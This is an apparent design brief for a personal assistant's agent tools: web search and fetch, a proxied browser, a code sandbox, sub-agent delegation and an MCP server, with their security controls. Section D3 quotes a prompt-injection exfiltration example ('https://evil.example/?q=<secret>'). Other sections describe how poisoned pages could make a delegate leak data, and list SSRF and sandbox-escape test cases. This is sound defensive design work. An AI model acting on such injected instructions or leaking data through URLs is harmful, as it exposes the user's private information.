# Phase 17 — Agent tools (brief)

Status: written 2026-12-05 after Phase 16 closed on `integ/phase-13`
(`docs/research/2026-12-friday-v2-plan.md` §D Phase 17; owner decisions
v2-d2: code only through a sandbox, gated; v2-d6: SearXNG sidecar locally
first); revised the same day after an independent review (REVISE: 6
major, 8 minor), APPROVE on round 2 (minors folded in). Note (branch 7): D8's
runner token arrives as an environment variable read then popped, not a
0400 file (ADR-021 decision 9). Note (branch 8, ADR-021 decision 10): D9's
`task_create` is `proposable=False` yet created with origin `mcp`, so
`create_request`'s "non-proposable = person only" rule now also admits an
origin the tool itself names in `request_origins` (and refuses an `mcp`
origin/channel for any tool that does not name `mcp`); with
`MCP_SERVER_ENABLED=false` the endpoint answers 404 *after* authentication
(other credentials keep their 401/403); any `Origin` header is refused and
batches are not accepted. Integration branch: `integ/phase-13`. Everything stays on this Mac:
no new published port; the only new listener is a path on the existing
`127.0.0.1:8001` web port (the MCP endpoint, D9). Every new sidecar is
behind a compose **profile, off by default** (the Mac has 8 GB and Postgres
already crashes under memory pressure).

Status (2026-12-05): **Complete.** All nine branches are merged (or, for
the closeout, proposed for merge) on `integ/phase-13` after independent
review: 1 `feat/p17-session-search` (GIN index over `Message.content`,
`session_search` read, `/chat` search box), 2 `feat/p17-web-search`
(SearXNG sidecar, profile `search`, `web` manifest, ADR-021 Proposed), 3
`feat/p17-web-fetch` (guarded arbitrary-URL GET, readability extraction,
`WebSeenUrl` provenance), 4 `feat/p17-browser` (`browser` + `egress-proxy`
sidecars, profile `browser`, owner allowlist, `browser_read`,
`browser_screenshot`, `BrowserCapture`), 5 `feat/p17-browser-act` (gated
`browser_act`, credential/payment refusals), 6 `feat/p17-delegate`
(bounded depth-1 `agent_delegate`), 7 `feat/p17-code-sandbox` (`sandbox`
app, `code-runner` sidecar, profile `sandbox`, gated `code_run`), 8
`feat/p17-mcp-server` (`mcp_server` app, PAT kind/channel/origin `mcp`,
read + propose tools) and 9 `chore/p17-closeout` (the cross-app e2e in
`ops/tests/test_agent_tools_e2e.py`; the sandbox escape suite extended and
the new browser egress suite `connectors/tests/test_browser_egress_live.py`,
markers `sandbox_live` / `browser_live`, skipped unless pointed at the real
sidecars; runbook `docs/runbooks/agent-tools.md` with owner steps, memory
budget and preflight rows; the deferred review minors: session-search
marker characters stripped before `ts_headline` and an empty-marker guard
in the UI, the MCP body cap checked on `Content-Length` before reading).
Deferred (unchanged, see Deferred below): keyed search APIs, vision on
screenshots, persistent/logged-in browser profiles, `browser_act` from a
flow without a card, sandbox packages/files/other languages, unattended
`code_run`, MCP over stdio/SSE and resources/prompts, MCP in company
workspaces, delegates from channels/voice and depth > 1, semantic session
search, company-workspace `web`/`browser` bindings; and every live check
against the real sidecars (the two live suites and the go/no-go are the
owner's, with images pinned and profiles started).

## Goal
Give Friday the working tools OpenClaw and Hermes agents have — search the
web, read a page, drive a browser, look up past conversations, hand a
sub-task to a bounded helper, run a bit of code — and let Claude Code /
Codex reach Friday as an MCP server, **without widening Friday's rules**:
every LLM call goes through the gateway with a `ModelUsage` row; anything
that changes the world (a form submit, running code) is a gated card;
everything fetched from the internet is **untrusted data**, fenced, never
instructions and never enough to approve anything; no tool can reach a
private address; an MCP client can read and propose, never decide.

## Baseline (verified against the code)
- **Read tools.** `tools/registry.py:342` `ReadToolSpec` is the ungated read
  the chat router may pick: Friday-authored name/description, strict
  argument serializer, `data_class` (`firm`/`personal`), `channels`,
  `execute`, required `is_available`, optional `mode="async"` with
  `start_async`/`fetch_async` (Phase 12 D11, result arrives as one
  follow-up message via `assistant.models.PendingFollowUp`,
  `assistant/models.py:271`), `accepts_context` (`ToolCallContext.source_text`
  = the owner's own message, `tools/registry.py:300`) and `scope_fields`
  (ADR-019: a flow may fill them with literals only).
  `READ_CHANNELS` (`tools/registry.py:267`): `firm` → web, cli,
  node_voice, flow; `personal` → web, node_voice, flow. `NO_READ_CHANNELS`
  (`:277`) refuses openai, hook, node and every `channels` kind at
  registration. `run_read_tool` (`:513`) denies reads inside an unattended
  run unless the approved flow version lists them.
- **Gated tools.** `ToolSpec` (`tools/registry.py:56`): `validate_request`
  before the card exists, `create_execution` in the approval transaction,
  `dispatch` on commit, `describe_execution` for the card. Decisions are web
  only (`approvals/services.py:297` `_check_channel_is_web`);
  `create_request` (`:319`) requires `origin` and `channel`.
  `ApprovalRequest.Origin` (`approvals/models.py:26`) = human, agent,
  harness, flow; `RequestedChannel` (`:42`) has no `mcp` value.
- **Connector reads.** Manifests register their reads through
  `connectors/reads.py:287` `register_reads`; `perform_read` (`:164`) runs
  serializer, scope check, per-call class, scrub, size cap, fence and the
  `connector.read` audit. Availability = an enabled binding in the
  workspace. Phase 15's declarative HTTP bridge
  (`connectors/bridges/http.py`, header `:1-35`, `fetch` `:285`) already
  does an SSRF-guarded, IP-pinned, redirect-checked, byte-capped GET for a
  **fixed** host per operation; the guard itself is
  `connectors/http_guard.py` (`is_public` `:43`, `resolve_public` `:72`).
  `fetch` builds only `https` URLs on port 443. `connectors.reads`'
  `execute(*, workspace, actor, args, channel)` and `start_async` take no
  `ToolCallContext`, and `ToolCallContext` carries no conversation id.
  There is no arbitrary-URL fetch, no HTML extraction, no web search and no
  browser anywhere in the backend (no `searx`, `playwright`, `readability`
  in `backend/pyproject.toml` or the compose files; `@playwright/test` is a
  frontend **dev** dependency for e2e only, `frontend/package.json:47`).
- **Fencing.** `assistant/context.py:262` `render_connector_block` wraps a
  read result as `<connector_result source=… tool=…>` with fence-word
  neutralisation; `:313` `render_inbound_message_block` does the same for
  channel text (Phase 16 D6).
- **Agents.** `agents.Agent` (`agents/models.py:33`) is a planned run of
  ≤ `AGENT_MAX_PLAN_STEPS` (10) steps with `gateway_calls_used` against
  `AGENT_MAX_GATEWAY_CALLS` (20, `config/settings/base.py:1071`); a `read`
  step (`agents/execution.py:243` `run_read_step`) is knowledge retrieval +
  one `agent.read_step` summary — it calls **no** read tool; a
  `tool_request` step only requests a card. Nothing delegates from a chat
  turn, and there is no depth concept.
- **Conversations.** `assistant.Conversation` has `created_by`, one-way
  `private` and `personal_data` flags and `opened_via`
  (`assistant/models.py:27-90`); `Message.content` holds every turn,
  `channel` (`:194`) and `input_mode` text/voice (`:206`) — voice turns are
  ordinary messages. `voice.VoiceTurnTrace` (`voice/models.py:34`) holds
  timings only, no text. There is **no** full-text search: no
  `SearchVector`, `GinIndex` on text, or `pg_trgm` anywhere in `backend/`.
  Neither `Conversation` nor `Message` has a trash/deleted field.
- **Tasks.** `tasks.Task.Status` is open/done/cancelled only; the chat's
  task draft is confirmed on web from a draft message
  (`draft_message_id`) — nothing an external client could reuse.
- **Memory search.** `memory/retrieval/hybrid.py` embeds the query through
  the gateway and falls back to full-text only on `GatewayError`.
- **PATs** have no scope field.
  The chat page is `frontend/src/app/(shell)/chat/page.tsx`.
- **Code execution.** Flow step kinds are `read, transform, foreach, notify,
  llm, approval` (`flows/schema.py:20`) — no code step (v2-d2). The harness
  runs coding agents in its own containers; nothing runs owner/model code.
- **MCP.** Friday is an MCP **client** only (`connectors/mcp_client.py`,
  the stdio bridge and HTTP relay sidecars on the `internal: true`
  `connectors` network, `deploy/docker/compose.yml:31` anchor
  `x-connector-sidecar`, networks `:432-450`). There is no MCP server.
  `PersonalAccessToken.Kind` (`accounts/models.py:103`) = cli, openai,
  hook, node_voice; `MINTABLE_PAT_KINDS` (`:170`) is the web-mint list.
- **Compose.** Published ports are all `127.0.0.1` (web `:49`, node gateway
  `:270`, Postgres `:396`, Redis `:415`). Sidecar pattern already proven:
  `compressor` (read-only root, `cap_drop: ALL`, `no-new-privileges`,
  internal network only) and `signal-cli` (profile, owner-pinned image,
  internal network + its own egress network).
- **Import contracts.** 59 import-linter contracts in
  `backend/pyproject.toml` (`[tool.importlinter]` `:97`); `tools` must not
  import `assistant`, `approvals` or `agents`; `ai_core` imports no
  business app.

## Decisions

### D1 — Where each tool lives (one-way imports)
| Tool (registry name) | Kind | Lives in | Registered through |
|---|---|---|---|
| `web_search` | read, sync, `firm` | `connectors` (native manifest `web`) | `register_reads` |
| `web_fetch` | read, sync, `firm` | `connectors` (manifest `web`) | `register_reads` |
| `browser_read`, `browser_screenshot` | read, async, `firm` | `connectors` (native manifest `browser`) | `register_reads` |
| `browser_act` | gated `ToolSpec` | `connectors` (`writes.py` pattern) | `register_tool` |
| `session_search` | read, sync, `personal` | `assistant` (assistant → tools is allowed) | `register_read_tool` |
| `agent_delegate` | read, async, `firm` | `agents` (agents → tools allowed) | `register_read_tool` |
| `code_run` | gated `ToolSpec` | new kernel app `sandbox` | `register_tool` |
| `task_create` (D9) | gated `ToolSpec` | `tasks` (tasks → tools) | `register_tool` |
| MCP endpoint | HTTP view | new kernel app `mcp_server` | — |

New kernel apps `sandbox` and `mcp_server` join every kernel-wide contract
(no `config`, `core` imports neither, `ai_core`/`audit` import neither).
`sandbox` may import core, workspaces, accounts, audit, tools; never
assistant, approvals, agents, flows, connectors. `mcp_server` may import
core, workspaces, accounts, audit, tools, tasks, memory, proactive,
approvals (for `create_request` and the list), assistant (search service);
nothing imports `mcp_server`. Each branch adds its contracts and the
reviewer runs `uv run ruff check . && uv run lint-imports`.

The `web` and `browser` manifests are **personal-workspace only** in v1
(company-workspace HTTP connectors stay deferred from Phase 15 D6) and,
like every connector, need an enabled binding: off until the owner turns
them on in `/connectors`.

### D2 — Web search (SearXNG sidecar, v2-d6)
- Sidecar `searxng`, profile `search`, image **owner-pinned by digest**
  (`SEARXNG_IMAGE=repo@sha256:…` in `deploy/docker/.env`; unset → no image,
  the profile refuses to start — the `signal-cli` pattern), `mem_limit:
  256m`, read-only root + tmpfs, `cap_drop: ALL`, `no-new-privileges`,
  settings file mounted read-only from `deploy/searxng/settings.yml`
  (JSON format on, limiter off, image proxy off, no plugins that fetch
  result pages, a short engine list). Networks: internal `search` (shared
  with web and worker only) + its own `search-egress`; no published port.
- `WEB_SEARCH_URL` default `http://searxng:8080`; settings refuse any value
  whose host is not `searxng` or loopback (Signal D5 rule).
- `web_search(query, max_results≤8, language?)` → title, URL, snippet per
  hit (projection, lists capped, each field length-capped), fenced as
  `<connector_result source="web" tool="web_search">`. Only `http(s)`
  result URLs survive; the query is capped at 200 chars (a search query
  is itself an outbound channel — ADR-021 records the residual risk); it
  is never logged, only its hash
  (`connector.read` audit unchanged). Per-workspace rate limit
  `WEB_SEARCH_PER_HOUR` (default 60). In a flow `query` is a `scope_field`
  (literal only).
- A keyed API provider (Brave/Tavily through the credential vault) is
  **deferred**; the manifest keeps a `provider` setting so it can be added
  without changing the tool.

### D3 — Web fetch (readability, URL provenance)
- `web_fetch(url)` GETs one public `http(s)` page from the calling process (web or worker) through
  the Phase 15 executor's guarded dial (generalised from a fixed host to a
  validated URL: DNS name only, every address public, IP-pinned, no proxy
  env, same-host https redirects ≤ 3 with the guard re-run, `text/html` /
  `text/plain` only, 2 MB streamed cap, 10 s deadline). This **extends**
  the executor (today `https`/443 only) to `http`/80 as well; ports 80/443
  only; no userinfo; no IP literals.
- Extraction: `readability-lxml` (+ `lxml`, pinned and hash-locked) with
  network and entity resolution off; output plain text with headings,
  capped at `CONNECTOR_RESULT_MAX_CHARS`; links dropped except a capped
  list of absolute `http(s)` URLs. Fenced like D2.
- **Context plumbing (first commit of branch 3).** `ToolCallContext` gains
  `conversation_id` (an opaque string, empty outside a chat turn);
  `connectors.reads.register_reads`/`perform_read` pass `context` through
  to `execute` and `start_async` for manifests that set `accepts_context`
  (`web_search`, `web_fetch`, `browser_read`, `browser_screenshot`; the
  opt-in is added to `connectors/manifest.py` policies). The
  assistant fills it; `connectors` still never imports `assistant`.
- **Provenance rule (exfiltration guard).** A page can carry instructions
  that ask the model to fetch `https://evil.example/?q=<secret>`. So the
  URL must be either (a) present verbatim in the owner's own message of the
  turn (`accepts_context`, `ToolCallContext.source_text`), or (b) a URL
  returned by `web_search` or listed by a `web_fetch` in **this
  conversation** within the last hour (stored as hashes in a small
  `WebSeenUrl` table, workspace + conversation scoped, 24 h retention).
  Anything else → `ReadToolError("url_not_provided")` with a Friday
  template ("Bu adresi mesajında yazarsan açarım."). In a flow `url` is a
  `scope_field` (literal only). A delegate child (D7) runs with the
  **parent's** `conversation_id`, so rule (b) applies to URLs its own
  `web_search` returned (a poisoned page can still pre-list a few URLs: a
  low-bandwidth residual recorded in ADR-021); rule (a) never applies to a child (its task text
  is model-written, so `source_text` is empty).
- No cookies, no auth headers, no POST: a fetch is anonymous.

### D4 — Browser sidecar and egress proxy
- Sidecar `browser`, profile `browser`: a Friday-written small HTTP service
  (`backend/connectors/docker/browser_service.py`, image
  `Dockerfile.browser` on the official Playwright Python base, **digest
  pinned in the Dockerfile**, Chromium only) with three endpoints —
  `/render`, `/screenshot`, `/act` — authenticated by a shared secret from
  env (`BROWSER_SERVICE_TOKEN`, set for `browser` and worker only).
  `mem_limit: 1g`, `shm_size: 256m`, `pids_limit`, read-only root + tmpfs
  profile dir, `cap_drop: ALL`, `no-new-privileges`, non-root user, one
  fresh incognito context per call (no persistent profile, no cookies
  survive), downloads, file chooser, notifications, geolocation, camera,
  microphone and clipboard all denied; service workers blocked.
- Network: internal `browser` only (shared with worker). Its **only** way
  out is `HTTPS_PROXY`/`HTTP_PROXY` → sidecar `egress-proxy` (on `browser`
  + `browser-egress`), a Friday-written stdlib CONNECT/HTTP proxy
  (`backend/connectors/docker/egress_proxy.py`) that allows a request only
  when the host is on the **owner allowlist** pushed from Friday
  (`BrowserAllowedHost`, workspace-scoped, edited on `/connectors` by the
  owner only; the worker sends the current list with each call, the proxy
  holds it per call id: Chromium authenticates to the proxy with
  `Proxy-Authorization` user=`call_id`, password=`BROWSER_SERVICE_TOKEN`;
  a call's allowlist expires with the call, at most 60 s) **and** every resolved address passes the
  `http_guard.is_public` rule (copied logic, pinned dial, no DNS rebinding);
  ports 80/443 only. Subresources from non-allowlisted hosts are refused
  (pages may render incompletely — accepted). `--proxy-bypass-list` is
  empty; WebRTC is disabled so it cannot leak around the proxy.
- `browser_read(url)` → rendered DOM text through the same extractor as
  D3 (the sidecar returns HTML, the worker extracts), fenced
  `source="browser"`. `browser_screenshot(url)` → a PNG ≤ 2 MB stored as
  `BrowserCapture` (workspace-scoped, 7-day retention, shown to the owner
  in the chat; **the model gets only "ekran görüntüsü alındı"**, never the
  image — no vision path in v1). Both async (Phase 12 D11 follow-up),
  30 s deadline, same provenance rule as D3 plus the allowlist.
- Settings refuse `BROWSER_URL` hosts other than `browser`/loopback.

### D5 — `browser_act` (gated)
- A gated card holding: the start URL (allowlisted), a list of ≤ 10 steps
  (`goto`, `click`, `fill`, `select`, `check`, `submit`, `wait_for`), each
  with a CSS/role selector and, for `fill`, the literal value. The card
  shows every step in Friday-authored words with the value in full
  (`describe_payload`); approve on web only.
- Refusals in `validate_request` and again in the sidecar: any `fill` into
  `input[type=password]`, an `autocomplete` of `cc-*`/`current-password`/
  `new-password`/`one-time-code`, or a field whose label matches a closed
  credential/payment vocabulary → `credential_field` (Friday never types
  credentials or payment data, matching the house safety rules); file
  inputs refused; a navigation to a non-allowlisted host aborts the run.
- After execution: a screenshot of the final page (`BrowserCapture`) and a
  closed outcome code; no page text is fed back automatically. One run per
  card (no replay), `deny_if_unattended` — a flow may only **propose** it
  through an `approval` step.
- Proposed by the chat router only from a web turn (`list_tool_names()`
  includes it; channel turns never create cards, ADR-020).

### D6 — Session search
- A functional GIN index on `to_tsvector('simple', content)` for
  `assistant.Message` (`simple` config: Turkish and English mixed, no
  stemmer to guess wrong), created `CONCURRENTLY` in a separate
  non-atomic migration.
- Service `assistant.search.search_messages(actor, workspace, q, limit)`:
  `Message.objects.for_actor(actor, workspace)` restricted to conversations
  `created_by=actor` (never another member's, even in a company
  workspace), ranked by `ts_rank` then
  recency, snippets via `ts_headline` capped at 200 chars; `q` parsed with
  `websearch_to_tsquery('simple', q)` (no raw tsquery syntax); the query
  expression matches the index expression exactly, and a test asserts the
  plan uses the index (the `session_search_index` preflight runs the same
  `EXPLAIN`).
- Read tool `session_search(query, limit≤10)`: `personal` class (it marks
  the conversation `personal_data` like any personal read), channels web
  and node_voice only (no flow in v1), fenced `source="sessions"` because
  past assistant replies may quote earlier untrusted content.
- UI: a search box on `/chat` (`GET /api/v1/assistant/search?q=` through a
  BFF route), results link to the conversation; same scoping; throttled
  with the `chat` scope.
- No new text store: the index is over the existing column; a deleted
  conversation's messages disappear from results with their rows.

### D7 — `agent_delegate` (bounded sub-agent)
- An **async read tool** registered by `agents`: `agent_delegate(task)`
  starts a child `Agent` row (`kind=delegate`, new field `parent_message`,
  `depth=1`) and returns; the result comes back as one follow-up message
  (existing `PendingFollowUp`).
- The child gets **its own context**: the task text only (no conversation
  history, no memory overlay, no firm profile), and may call only a closed
  list of read tools: `web_search`, `web_fetch`, `browser_read` and
  no knowledge retrieval in v1. **No `session_search`** and no personal
  read: a delegate reads untrusted pages, so it must hold no personal data
  it could be talked into sending out through a search query or URL.
  It can never call `agent_delegate` (depth 1), a gated tool or a
  connector write; it proposes nothing.
- Loop: a `agent.delegate` planner call picks the next read or "done",
  ≤ `AGENT_DELEGATE_MAX_STEPS` (6) reads and ≤
  `AGENT_DELEGATE_MAX_GATEWAY_CALLS` (8), 120 s wall clock, then one
  `agent.delegate_summary` call. Every call through the gateway with
  `ModelUsage` (purpose, prompt version, workspace). Read results enter
  the child's prompt fenced; the summary returned to the parent is itself
  fenced as `source="delegate"` (it was built from untrusted pages).
- Data class: the child inherits the parent conversation's
  `personal_data` flag for provider routing (personal-data providers only
  when set), but its task text is the only parent content it sees.
- Channels: web only in v1. One running delegate per conversation; a
  per-workspace daily cap `AGENT_DELEGATE_PER_DAY` (20).

### D8 — `code_run` (network-less sandbox, gated)
- New kernel app `sandbox` registers the gated tool `code_run(language=
  python, code, input_json?)`. The card shows the full code and the input
  (truncated display, full hash). Approve on web → `dispatch` sends it to
  the runner; the result (stdout/stderr ≤ 16 KB each, exit code, duration)
  is stored on `CodeRun` and shown to the owner on the card
  (`describe_execution`) and `/approvals` only (`dispatch` enqueues a
  Celery task; only the worker reaches the runner, as for `browser_act`) — no follow-up message and
  no model text in v1 (`sandbox` cannot import `assistant`, and a gated
  dispatch runs outside the turn that proposed it).
- Sidecar `code-runner`, profile `sandbox`: a Friday-written stdlib server.
  The container keeps **only** `CAP_SETUID` and `CAP_SETGID`
  (`cap_drop: ALL`, `cap_add` those two); the runner starts as root inside
  the container, reads `CODE_RUNNER_TOKEN` from a root-owned 0400 file into
  memory, then serves. Each job is a fresh child: fork, `setgroups([])`,
  `setgid`/`setuid` to a fixed unprivileged uid (no capabilities left,
  `no-new-privileges` stops regaining them), then creates its own job dir under the sticky tmpfs and `exec`s with
  `RLIMIT_CPU` 10 s, `RLIMIT_AS` 256 MB, `RLIMIT_NPROC`, `RLIMIT_FSIZE`
  1 MB, a scrubbed environment, `-I -S` Python, cwd in a per-job tmpfs
  dir, killed at a 15 s wall clock. Container: `read_only`, tmpfs `/tmp`,
  `no-new-privileges`, `pids_limit: 64`, `mem_limit: 384m`, the default
  seccomp profile, **no egress**: only the `internal: true` `sandbox` network
  (runner + worker). The child shares the runner's network namespace, so
  it can reach the runner's own port and the worker: the runner
  authenticates every request with the token and the worker opens no
  listener. The token is never in the child's environment, and the
  child's uid cannot read the token file, the runner's memory or
  `/proc/<runner>/environ`.
- No packages beyond the stdlib in v1; no file inputs other than
  `input_json` (≤ 64 KB). Flows may propose `code_run` through an
  `approval` step only (v2-d2); it is never on an unattended allowlist.
- An **escape suite** (closeout) runs against the real runner: DNS and
  TCP out fail, the worker/web/Postgres/Redis hosts are unreachable, the
  token file, the runner's memory and `/proc/<runner>/environ` are
  unreadable by the job uid, the runner refuses an unauthenticated request
  from the job, writes outside the tmpdir
  fail, fork bombs and memory hogs are killed, output is capped. The
  go/no-go requires zero passes for the attacker.

### D9 — Friday as an MCP server
- New kernel app `mcp_server`: one Streamable HTTP endpoint
  `POST /api/v1/mcp` on the existing web service (`127.0.0.1:8001` only;
  `DJANGO_ALLOWED_HOSTS` unchanged), JSON-RPC `initialize`, `tools/list`,
  `tools/call`, `ping`; no resources, prompts, sampling or server-initiated
  requests; no SSE stream in v1 (responses are single JSON bodies).
  `MCP_SERVER_ENABLED` default `false`.
- Auth: a new PAT kind `mcp` (added to `MINTABLE_PAT_KINDS`, minted on web
  by the owner, bound to the personal workspace, 90-day expiry), accepted
  **only** at this endpoint; every other PAT kind is refused here and an
  `mcp` token is refused everywhere else. New request channel `mcp`
  (`CHANNEL_MCP` in `core/channels.py`), added to `NO_READ_CHANNELS` in
  `tools/registry.py` so no connector read can ever run over it, and to
  `RequestedChannel` (choices-only migration); the existing PAT
  authenticators gain an explicit refusal of `kind=mcp` (tested).
  `PersonalAccessToken` gains `scopes` (JSON list, default `["firm"]`,
  migration; only `mcp` tokens may carry anything else), set by the mint
  serializer. Rate limit per token
  (`MCP_RATE`, 60/min). Every call audited `mcp.call` (tool, outcome,
  token prefix; never arguments' text).
- Tools (Friday-authored names and descriptions, strict argument schemas):
  - read: `tasks_list` (open tasks), `notices_list` (recent proactive
    notices), `approvals_list` (pending cards: tool, summary, age — no
    payload values), `memory_search` and `session_search` — the last two
    return personal data to an **external** model, so they are off unless
    the token carries the `personal` scope, which the owner ticks at mint
    time under a warning; default scope `firm` only. `memory_search` over
    MCP is **full-text only**: branch 8 adds `semantic=False` to
    `memory.retrieval.hybrid.retrieve` (no `_embed`, `query_vector=None`)
    and a test asserts `ai_core` is never called;
    `session_search` is D6's service.
  - propose: `propose_task(title, notes?)` → a new gated tool
    `task_create` (`ToolSpec`, `create_request(origin=mcp, channel=mcp)`):
    approving the card creates the `Task`; and `propose_approval(tool,
    args)` → `create_request(origin=mcp, channel=mcp)` only for a tool on
    the closed `MCP_PROPOSABLE_TOOLS` allowlist (code-defined; `task_create`
    and the existing low-risk writes; **never** `browser_act`, `code_run`,
    `channel_send`, deploys or purges), at most 10 pending `mcp`-origin
    cards per workspace. Every such card shows "Claude Code önerdi"
    (origin `mcp`); the owner decides on web like any other card. New
    `Origin.MCP` (choices-only migration). `MCP_PROPOSABLE_TOOLS` in v1 is
    exactly `{"task_create"}`; widening it is a reviewed code change.
    `task_create` is `proposable=False` (the chat keeps its draft path; the
    router never proposes it) and reachable only through this list; the
    task it creates carries a distinct `source="mcp"` shown on the card and
    the task. `approvals_list` summaries are closed Friday templates. The
    endpoint checks `Host` against `DJANGO_ALLOWED_HOSTS` and sends no CORS
    headers.
  - **No** decide, delete, send, run, or settings tool; ADR-004 holds:
    the client can never approve, and `approvals` refuses decisions over
    `mcp` by the existing web-only check.
- No MCP tool makes an LLM or embedding call inside Friday (the
  full-text rule above is what guarantees it, and a test asserts the
  gateway is never called on the MCP path); results are plain JSON text,
  size-capped.
- Docs: `docs/mcp/friday-server.md` with the Claude Code config snippet
  (`claude mcp add --transport http friday http://127.0.0.1:8001/api/v1/mcp
  --header "Authorization: Bearer …"`), the token is the owner's to paste.
  A stdio shim is deferred.

### D10 — ADR, settings, preflight
- **ADR-021 (Proposed)** "Agent tools: untrusted web, sandboxed execution,
  Friday as an MCP server": the provenance rule (D3), the browser egress
  allowlist (D4), credential-field refusal (D5), delegate bounds (D7), the
  sandbox threat model (D8), the `mcp` channel/origin and the `personal`
  scope warning (D9) and the residual search-query channel (D2); amends
  ADR-010 (new no-read channel) and ADR-004 (new origin, no new decider).
  Written by branch 2 (web sections); branches 4, 5, 6, 7 and 8 amend it
  in the same branch that lands each mechanism.
- `.env.example` gains every new setting with safe defaults; no real
  values. Sidecar images: SearXNG owner-pinned, Playwright base pinned in
  the Dockerfile, runner and proxy built from the repo.
- Preflight rows (`ops/preflight.py`): `web_search` (binding on → SearXNG
  answers a probe query; off → PASS "not enabled"), `browser_sidecar`
  (binding on → `/healthz` via the token; allowlist non-empty else WARN),
  `browser_egress` (proxy refuses a private address and a non-allowlisted
  host), `code_sandbox` (profile up → the runner's isolation self-check:
  no route out), `mcp_tokens` (enabled → active `mcp` tokens, expiry < 14
  days WARN, any `personal`-scoped token WARN), `session_search_index`
  (the GIN index exists).

## Branches (in order; each reviewed by an independent Sonnet reviewer,
APPROVE before merge into `integ/phase-13`)
1. `feat/p17-session-search` — D6 (index migration, service, read tool,
   `/chat` search box, BFF route). No sidecar; lands first.
2. `feat/p17-web-search` — D2 + ADR-021 (Proposed): SearXNG profile
   `search`, `web` manifest with `web_search`, preflight `web_search`.
3. `feat/p17-web-fetch` — D3: guarded arbitrary-URL GET, readability
   extraction, `WebSeenUrl` provenance.
4. `feat/p17-browser` — D4: `browser` + `egress-proxy` sidecars (profile
   `browser`), allowlist model/UI, `browser_read`, `browser_screenshot`,
   `BrowserCapture`, preflight rows.
5. `feat/p17-browser-act` — D5: gated `browser_act`, card, credential
   refusals.
6. `feat/p17-delegate` — D7.
7. `feat/p17-code-sandbox` — D8: `sandbox` app, `code-runner` (profile
   `sandbox`), gated `code_run`, `CodeRun`, preflight `code_sandbox`.
8. `feat/p17-mcp-server` — D9: `mcp_server` app, PAT kind `mcp`, channel
   and origin `mcp`, tools, docs, preflight `mcp_tokens`.
9. `chore/p17-closeout` — e2e in `ops/tests/test_agent_tools_e2e.py`, the
   sandbox escape suite and browser egress suite (marked to run against the
   real sidecars when their profile is up, skipped otherwise, never in the
   default CI path), runbook `docs/runbooks/agent-tools.md` with owner
   steps (including the memory budget: the `browser` (1 GB + 256 MB shm),
   `search` (256 MB) and `sandbox` (384 MB) profiles are not run together
   with the voice or `signal` profiles on the 8 GB Mac), v2 plan §G.

## Tests (every branch)
- **Permission matrix (role × endpoint)** for every new API: search
  (owner, member, viewer of a company workspace, outsider, anonymous, each
  PAT kind), the browser allowlist (owner only writes), `BrowserCapture`
  reads (own workspace only), `CodeRun`/card reads, `/api/v1/mcp` (only
  `mcp` tokens; `mcp` token refused on chat, approvals decide, PAT mint).
- **Scope**: session search never returns another member's or another
  workspace's message; MCP reads are personal-workspace only; personal
  tools refused without the `personal` scope.
- **Untrusted content**: every fetched/search/browser/delegate/sandbox
  result is fenced; fence words inside a page are neutralised; a page
  asking to fetch an unseen URL gets `url_not_provided`; a page asking to
  approve anything produces no card; inside a delegate, a page asking to
  search for a stored personal fact finds no personal read to call.
- **SSRF / egress**: private, loopback, link-local, CGNAT, IPv4-mapped
  IPv6, DNS-rebinding, redirect-to-private, userinfo, non-80/443 port —
  all refused by `web_fetch` and by the proxy; WebRTC off.
- **Gates**: `browser_act` and `code_run` never run without a web
  approval; `deny_if_unattended`; credential fields refused; no replay.
- **Budgets**: delegate step/call/time caps, depth 1, one per
  conversation; every gateway call writes `ModelUsage` (mocked gateway —
  no real LLM in CI, rule 5).
- **Network guard**: tests never reach SearXNG, the browser, the proxy or
  the runner; fakes only (the `CHANNELS_BLOCK_NETWORK` pattern), except
  the closeout suites behind their profile marker.
- `uv run ruff check . && uv run ruff format --check . && uv run
  lint-imports && uv run pytest` and `vitest` green before each merge
  (each parallel run with its own `DJANGO_TEST_DATABASE_NAME`).

## Deferred
Keyed search APIs; vision on screenshots; persistent browser profiles or
logged-in browsing; `browser_act` from a flow without a card; packages,
files or other languages in the sandbox; unattended `code_run`; MCP over
stdio, SSE streaming, resources/prompts; MCP in company workspaces;
delegates from channels/voice and depth > 1; semantic (embedding) session
search; company-workspace `web`/`browser` bindings.

## Go / no-go (owner)
Browser and web tools used in at least two real flows or chats over two
weeks with no unexpected egress in the proxy log; the sandbox escape suite
passes with zero escapes; Claude Code reads Friday's tasks through the MCP
endpoint and a proposed card is decided on web. Live use of every sidecar
is the owner's step (images pinned, profiles started).
